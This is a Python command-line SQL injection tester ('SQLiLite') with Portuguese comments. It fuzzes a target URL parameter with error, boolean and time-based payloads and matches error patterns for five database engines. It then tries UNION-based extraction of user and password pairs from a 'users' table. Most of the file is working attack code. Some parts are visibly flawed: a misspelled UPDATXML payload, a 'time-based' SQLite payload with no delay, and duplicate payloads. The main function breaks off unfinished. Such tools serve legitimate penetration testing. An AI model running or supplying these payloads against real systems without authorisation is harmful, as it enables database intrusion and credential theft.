import argparse
import re
import time
import urllib.parse
import urllib.request
from concurrent.futures import ThreadPoolExecutor
from typing import Dict, List, Optional, Union


class SQLiTester:
    """
    Uma ferramenta de linha de comando para testes de SQL Injection.
    Suporta: MySQL, PostgreSQL, SQL Server, SQLite, Oracle.
    """

    def __init__(self, base_url: str, parameter: str, payload: str, 
                 method: str = "GET", data: Optional[Dict[str, str]] = None,
                 delay: float = 0.0, verbose: bool = True, 
                 error_patterns: Optional[List[str]] = None,
                 oracle: Optional[str] = None):
        
        self.base_url = base_url
        self.parameter = parameter
        self.payload = payload
        self.method = method.upper()
        self.data = data or {}
        self.delay = delay
        self.verbose = verbose
        self.oracle = oracle
        
        # Padrões de erro comuns por banco de dados
        self.error_patterns = error_patterns or {
            "mysql": [
                r"SQL syntax.*MySQL",
                r"warning.*mysql.*\[\d+\]",
                r"valid MySQL result",
                r"#\[10\d\d\]",
                r"#\[42\d\d\]",
                r"check the manual that corresponds to your MySQL server version",
                r"valid MySQL id",
                r"invalid number.*mysql",
                r"valid MySQL name",
                r"unknown mysql server"
            ],
            "postgresql": [
                r"PostgreSQL.*ERROR",
                r"Warning.*\Wpg_",
                r"valid PostgreSQL result",
                r"Npgsql\.",
                r"PG::",
                r"Warning.*\WPostgres",
                r"Postgres.*ERROR"
            ],
            "mssql": [
                r"Driver.*SQL[\-\_ ]*Server",
                r"\[SQL Server\]",
                r"ODBC SQL Server Driver",
                r"Warning.*\W(mssql|sqlsrv)_",
                r"\.System\.Data\.SqlClient\.",
                r"SQL Server.*Driver",
                r"Warning.*\WMicrosoft SQL Server"
            ],
            "sqlite": [
                r"SQLite/JDBCDriver",
                r"SQLite\.Exception",
                r"System\.Data\.SQLite\.SQLiteException",
                r"\[SQLITE_ERROR\]",
                r"SQLite error"
            ],
            "oracle": [
                r"\bORA-\d{5}",
                r"Oracle error",
                r"Warning.*\Woci_"
            ]
        }

    def log(self, message: str):
        if self.verbose:
            print(f"[*] {message}")

    def _construct_url(self, inject_value: str) -> str:
        """Constrói a URL final com o payload injetado."""
        params = self.data.copy()
        params[self.parameter] = inject_value
        
        if self.method == "GET":
            query_string = urllib.parse.urlencode(params)
            return f"{self.base_url}?{query_string}"
        else:
            return self.base_url

    def _send_request(self, url: str, payload: str = None) -> Dict:
        """
        Envia a requisição HTTP.
        Retorna um dict com status, headers, body e tempo de resposta.
        """
        headers = {
            "User-Agent": "SQLiLite/1.0 (Automated Testing)",
            "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8"
        }
        
        if self.method == "POST":
            params = self.data.copy()
            if payload is not None:
                params[self.parameter] = payload
            data = urllib.parse.urlencode(params).encode("utf-8")
            req = urllib.request.Request(url, data=data, headers=headers, method="POST")
        else:
            req = urllib.request.Request(url, headers=headers)

        start_time = time.time()
        try:
            with urllib.request.urlopen(req, timeout=10) as response:
                body = response.read().decode("utf-8", errors="ignore")
                status_code = response.status
                response_headers = dict(response.headers)
        except urllib.error.HTTPError as e:
            body = e.read().decode("utf-8", errors="ignore")
            status_code = e.code
            response_headers = dict(e.headers)
        except Exception as e:
            return {"status": 0, "body": str(e), "headers": {}, "time": time.time() - start_time}
        
        end_time = time.time()
        
        return {
            "status": status_code,
            "body": body,
            "headers": response_headers,
            "time": end_time - start_time
        }

    def _check_error(self, response_body: str) -> Optional[str]:
        """Verifica se a resposta contém padrões de erro do banco de dados."""
        for db_name, patterns in self.error_patterns.items():
            for pattern in patterns:
                if re.search(pattern, response_body, re.IGNORECASE | re.DOTALL):
                    return db_name
        return None

    def test_payload(self, payload: str, base_value: Optional[str] = None) -> Dict:
        """
        Testa um payload específico.
        Retorna resultados de detecção por erro, booleano e tempo.
        """
        if base_value is None:
            base_value = self.payload if self.payload else "1"

        # 1. Teste com o payload real
        response = self._send_request(self._construct_url(payload))
        
        # 2. Teste com um valor neutro (baseline)
        baseline_response = self._send_request(self._construct_url(base_value))

        results = {
            "payload": payload,
            "status": response["status"],
            "time": response["time"],
            "baseline_time": baseline_response["time"],
            "body_length": len(response["body"]),
            "baseline_body_length": len(baseline_response["body"]),
            "error_detected": None,
            "boolean_diff": False,
            "time_based": False,
            "error_db": None
        }

        # Detecção por Erro
        db_detected = self._check_error(response["body"])
        if db_detected:
            results["error_detected"] = True
            results["error_db"] = db_detected
            self.log(f"Erro do banco '{db_detected}' detectado no payload: {payload[:50]}...")

        # Detecção por Booleano (Diferença de tamanho/status)
        # Se o payload for verdadeiro, a página pode ser diferente da baseline
        # (Ex: WHERE 1=1 vs WHERE 1=2)
        if abs(results["body_length"] - results["baseline_body_length"]) > 100:
            results["boolean_diff"] = True
            self.log(f"Diferença de tamanho detectada (Diff: {abs(results['body_length'] - results['baseline_body_length'])} bytes)")

        # Detecção por Tempo
        if response["time"] - baseline_response["time"] > self.delay and self.delay > 0:
            results["time_based"] = True
            self.log(f"Time-based Injection detectada (Delta: {response['time'] - baseline_response['time']:.2f}s)")

        return results

    def run_fuzzing(self, payloads: List[str]) -> List[Dict]:
        """Executa a lista de payloads e retorna os resultados."""
        self.log(f"Iniciando fuzing com {len(payloads)} payloads...")
        results = []
        
        # Usa ThreadPool para acelerar testes (cuidado com rate limiting do servidor)
        with ThreadPoolExecutor(max_workers=5) as executor:
            future_to_payload = {
                executor.submit(self.test_payload, p): p for p in payloads
            }
            
            for future in future_to_payload:
                try:
                    result = future.result(timeout=15)
                    results.append(result)
                except Exception as e:
                    self.log(f"Erro ao processar payload: {e}")
        
        return results

    def extract_data(self, db_type: str, max_rows: int = 10) -> List[str]:
        """
        Tenta extrair dados básicos do banco de dados assumindo que o parâmetro é numérico
        e que existe uma tabela conhecida (users) ou tentando identificar o schema.
        Esta é uma simplificação para demonstração. Em produção, usaria UNION com 
        subqueries para descobrir colunas.
        """
        self.log(f"Tentando extrair dados do tipo {db_type}...")
        
        # Payloads de extração baseados em UNION
        # Assumindo que o parâmetro original é numérico
        if db_type == "mysql":
            # Descoberta do número de colunas
            for i in range(1, 11):
                union_payload = f"1 UNION SELECT {','.join(['1']*i)} -- -"
                res = self.test_payload(union_payload)
                if res["body_length"] > 0:
                    self.log(f"Número de colunas provável: {i}")
                    num_cols = i
                    break
            else:
                num_cols = 3 # Default

            # Extração de dados (users)
            # SELECT user, password FROM users LIMIT 10
            # Adaptado para UNION
            extract_payload = f"1 UNION SELECT NULL, NULL, CONCAT(user, 0x3a, password) FROM users LIMIT {max_rows} -- -"
            res = self.test_payload(extract_payload)
            
            # Extrai strings do body que pareçam dados
            # Heurística simples: procura por padrões que não estão na página original
            baseline = self._send_request(self._construct_url("1"))["body"]
            new_content = res["body"]
            
            # Remove conteúdo da baseline para isolar dados injetados
            # Esta parte é simplificada. Em uma ferramenta real, usaria regex mais sofisticada.
            potential_data = self._extract_new_strings(baseline, new_content)
            return potential_data

        # Implementações para outros bancos seriam similares com sintaxe específica
        self.log("Extração automática para este tipo de banco não implementada nesta demo.")
        return []

    def _extract_new_strings(self, original_text: str, modified_text: str) -> List[str]:
        """Extrai strings presentes no texto modificado mas não no original."""
        # Usa regex para encontrar palavras/frases
        words_orig = set(re.findall(r'\b\w+\b', original_text))
        words_mod = set(re.findall(r'\b\w+\b', modified_text))
        
        new_words = words_mod - words_orig
        # Filtra palavras comuns/HTML
        common_html_terms = {'div', 'span', 'class', 'id', 'html', 'body', 'head', 'meta', 'script', 'style'}
        filtered = [w for w in new_words if w not in common_html_terms and len(w) > 2]
        return filtered[:50] # Limita a saída

    def generate_payloads(self, base_value: str = "1") -> List[str]:
        """Gera uma lista robusta de payloads para testes iniciais."""
        payloads = [
            # Básicos de verificação
            f"{base_value}",
            f"{base_value}'",
            f"{base_value}''",
            f"{base_value} -- -",
            f"{base_value} #",
            f"{base_value} /* */",
            
            # Verificação de booleano
            f"{base_value} AND 1=1",
            f"{base_value} AND 1=2",
            f"({base_value}) AND 1=1",
            f"({base_value}) AND 1=2",
            
            # Time-based (MySQL)
            f"{base_value} AND SLEEP(5)",
            f"{base_value} AND BENCHMARK(5000000, SHA1('test'))",
            
            # Time-based (PostgreSQL)
            f"{base_value} AND pg_sleep(5)",
            
            # Time-based (SQL Server)
            f"{base_value} AND WAITFOR DELAY '0:0:5'",
            
            # Time-based (SQLite)
            f"{base_value} AND 1=1 AND (SELECT COUNT(*) FROM sqlite_master) > 0",
            
            # UNION (Procurando colunas)
            f"{base_value} UNION SELECT 1",
            f"{base_value} UNION SELECT 1,2",
            f"{base_value} UNION SELECT 1,2,3",
            f"{base_value} UNION SELECT 1,2,3,4,5",
            
            # Comentários e quebras de sintaxe
            f"{base_value}/**/",
            f"{base_value}/**/AND/**/1=1",
            
            # Payloads de erro (Error-based)
            f"{base_value} AND EXTRACTVALUE(1,CONCAT(0x7e,VERSION(),0x7e))",
            f"{base_value} AND UPDATXML(1,CONCAT(0x7e,VERSION(),0x7e),1)",
            f"{base_value} AND 1=CONVERT(int,VERSION())",
            
            # Payloads específicos para MySQL
            f"{base_value} AND 1=1 AND (SELECT 1 FROM (SELECT 1 UNION SELECT 2) a) = 1",
            
            # Payloads para PostgreSQL
            f"{base_value} AND 1=1 AND (SELECT 1 FROM (SELECT 1 UNION SELECT 2) a) = 1",
            
            # Payloads para SQL Server
            f"{base_value} AND 1=1 AND (SELECT 1 FROM (SELECT 1 UNION SELECT 2) a) = 1",
            
            # Payloads para SQLite
            f"{base_value} AND 1=1 AND (SELECT COUNT(*) FROM sqlite_master) > 0"
        ]
        
        # Remove duplicados
        return list(dict.fromkeys(payloads))

    def run(self):
        """Executa o teste completo."""
        self.log(f"Testando parâmetro '{self.parameter}' em {self.base_url}")
        
        # Gera payloads
        payloads = self.generate_payloads(self.payload)
        
        # Executa fuzing
        results = self.run_fuzzing(payloads)
        
        # Analisa resultados
        successful = [r for r in results if r["error_detected"] or r["boolean_diff"] or r["time_based"]]
        
        if successful:
            self.log("\n" + "="*50)
            self.log("INJEÇÃO SQL DETECTADA!")
            self.log("="*50)
            
            dbs = set(r["error_db"] for r in successful if r["error_db"])
            if dbs:
                self.log(f"Bancos de dados identificados: {', '.join(dbs)}")
            
            for r in successful:
                self.log(f"Payload: {r['payload']}")
                self.log(f"  - Status: {r['status']}")
                self.log(f"  - Erro: {r['error_detected']}")
                self.log(f"  - Booleano: {r['boolean_diff']}")
                self.log(f"  - Tempo: {r['time_based']}")
                self.log("-")
            
            # Tenta extração se houver detecção por erro
            if dbs:
                main_db = list(dbs)[0]
                self.log(f"\nTentando extração de dados usando {main_db}...")
                data = self.extract_data(main_db)
                if data:
                    self.log("Dados extraídos (amostra):")
                    for d in data:
                        self.log(f"  - {d}")
        else:
            self.log("\nNenhuma injeção SQL detectada com os payloads padrão.")
            self.log("Tente ajustar o parâmetro, o método ou os payloads.")


def main():
    parser = argparse.ArgumentParser(description="SQLiLite - Ferramenta de Teste de SQL Injection")
    parser.add_argument("url", help="URL base (ex: http://example.com/page.php)")
    parser.add_argument("-p", "--parameter", required=True, help="Nome do parâmetro (ex: id)")
    parser.add_argument("-d", "--data", default="1", help="Valor inicial/dummy do parâmetro (default: 1)")
    parser.add_argument("-m", "--method", choices=["GET", "POST"], default="GET", help="Método HTTP")
    parser.add_argument("--delay", type=float, default=0.0, help="Delay para detecção time-based (segundos)")
    parser.add_argument("-v", "--verbose", action="store_true", help="Modo detalhado")
    
    args = parser.parse_args()
    
    # Prepara a data se for POST
    data_dict = {}
    if args.method == "POST":
        # Para simplificar, assume que o usuário passará -d "key=value&key2=value2" ou apenas o valor
        # Se for um valor simples, assume que é para o parâmetro principal
        if "=" in args.data:
            # Múltiplos parâmetros
            for pair in args.data.split("&"):
                if "=" in pair:
                    k, v = pair.split("=", 1)
                    data_dict[k] = v
        else:
            data_dict[args.parameter] = args.data
    else:
        # Para GET, o valor é usado como payload base
        pass

    # Se for GET, não passamos data_dict para o construtor da URL de forma explícita 
    # pois o construtor usa self.data + self.parameter.
    # Ajuste